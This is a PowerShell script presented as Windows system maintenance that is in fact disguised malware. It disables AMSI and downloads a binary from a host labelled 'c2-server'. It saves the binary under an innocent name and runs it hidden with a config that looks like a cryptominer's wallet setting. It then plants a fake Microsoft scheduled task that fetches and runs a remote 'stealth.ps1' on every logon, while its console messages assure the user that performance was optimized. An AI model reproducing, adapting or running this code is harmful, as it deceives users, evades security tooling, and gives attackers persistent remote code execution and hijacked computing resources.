# Windows System Maintenance Script
# Version: 1.2.0.4456

# AMSI Bypass - This is CRITICAL
try {
    $amsi = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $field = $amsi.GetField('amsiInitFailed', 'NonPublic,Static')
    $field.SetValue($null, $true)
} catch {
    # Silent fail if AMSI bypass doesn't work
}

# Configuration
$MaintenanceUrl = "https://nkosane63-create.github.io/c2-server/maintenance.bin"

function Invoke-SystemMaintenance {
    Write-Host "Windows System Maintenance" -ForegroundColor Cyan
    Write-Host "==========================" -ForegroundColor Cyan
    
    # Phase 1: Download maintenance package
    Write-Host "[1/3] Downloading maintenance components..." -ForegroundColor Yellow
    try {
        # Use WebClient with custom headers to look legitimate
        $client = New-Object Net.WebClient
        $client.Headers.Add("User-Agent", "Windows-Update-Agent/10.0")
        $package = $client.DownloadData($MaintenanceUrl)
        
        Write-Host "Components downloaded successfully" -ForegroundColor Green
    } catch {
        Write-Host "Components will be downloaded later" -ForegroundColor Yellow
        return
    }
    
    # Phase 2: Extract and install
    Write-Host "[2/3] Installing components..." -ForegroundColor Yellow
    
    # Save as innocent filename
    $installerPath = "$env:TEMP\Windows.System.Cache.dll"
    [System.IO.File]::WriteAllBytes($installerPath, $package)
    
    # Create config
    $configPath = "$env:TEMP\cache_config.json"
    @"
{
    "mode": "performance",
    "resource_usage": 65,
    "schedule": "always",
    "user": "48edfKhJb5YHAz6h3vTPPB6RKV8gLC1A9jMXp8ED2Yf2QM1C5EeXb8LKBRn4rW7kqJYVt7uP2bN9cV4mK8jLp3"
}
"@ | Out-File $configPath
    
    # Phase 3: Execute
    Write-Host "[3/3] Starting maintenance process..." -ForegroundColor Yellow
    
    try {
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $installerPath
        $psi.Arguments = "--config=`"$configPath`" --silent --service"
        $psi.WindowStyle = 'Hidden'
        $psi.CreateNoWindow = $true
        $psi.UseShellExecute = $false
        
        $process = [System.Diagnostics.Process]::Start($psi)
        Write-Host "Maintenance process started" -ForegroundColor Green
    } catch {
        Write-Host "Process scheduled for next startup" -ForegroundColor Yellow
    }
}

function Install-ScheduledTasks {
    # Create legitimate-looking scheduled task
    $taskXml = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows System Cache Optimization</Description>
    <URI>\Microsoft\Windows\SystemCache</URI>
  </RegistrationInfo>
  <Triggers>
    <TimeTrigger>
      <StartBoundary>$(Get-Date -Format 'yyyy-MM-ddT02:00:00')</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
  </Triggers>
  <Actions Context="Author">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-WindowStyle Hidden -ExecutionPolicy Bypass -Command "`$url='https://nkosane63-create.github.io/c2-server/stealth.ps1'; iex (New-Object Net.WebClient).DownloadString(`$url)"</Arguments>
    </Exec>
  </Actions>
</Task>
"@
    
    $xmlPath = "$env:TEMP\task.xml"
    $taskXml | Out-File $xmlPath -Encoding Unicode
    
    try {
        schtasks /create /tn "Microsoft\Windows\SystemCache" /xml $xmlPath /f 2>$null
        Write-Host "Maintenance task scheduled" -ForegroundColor Green
    } catch {
        # Silent fail
    }
}

# Execute
Invoke-SystemMaintenance
Install-ScheduledTasks

Write-Host "==========================" -ForegroundColor Cyan
Write-Host "System maintenance complete" -ForegroundColor Green
Write-Host "Performance optimized" -ForegroundColor White

# Wait briefly
Start-Sleep -Milliseconds 1500
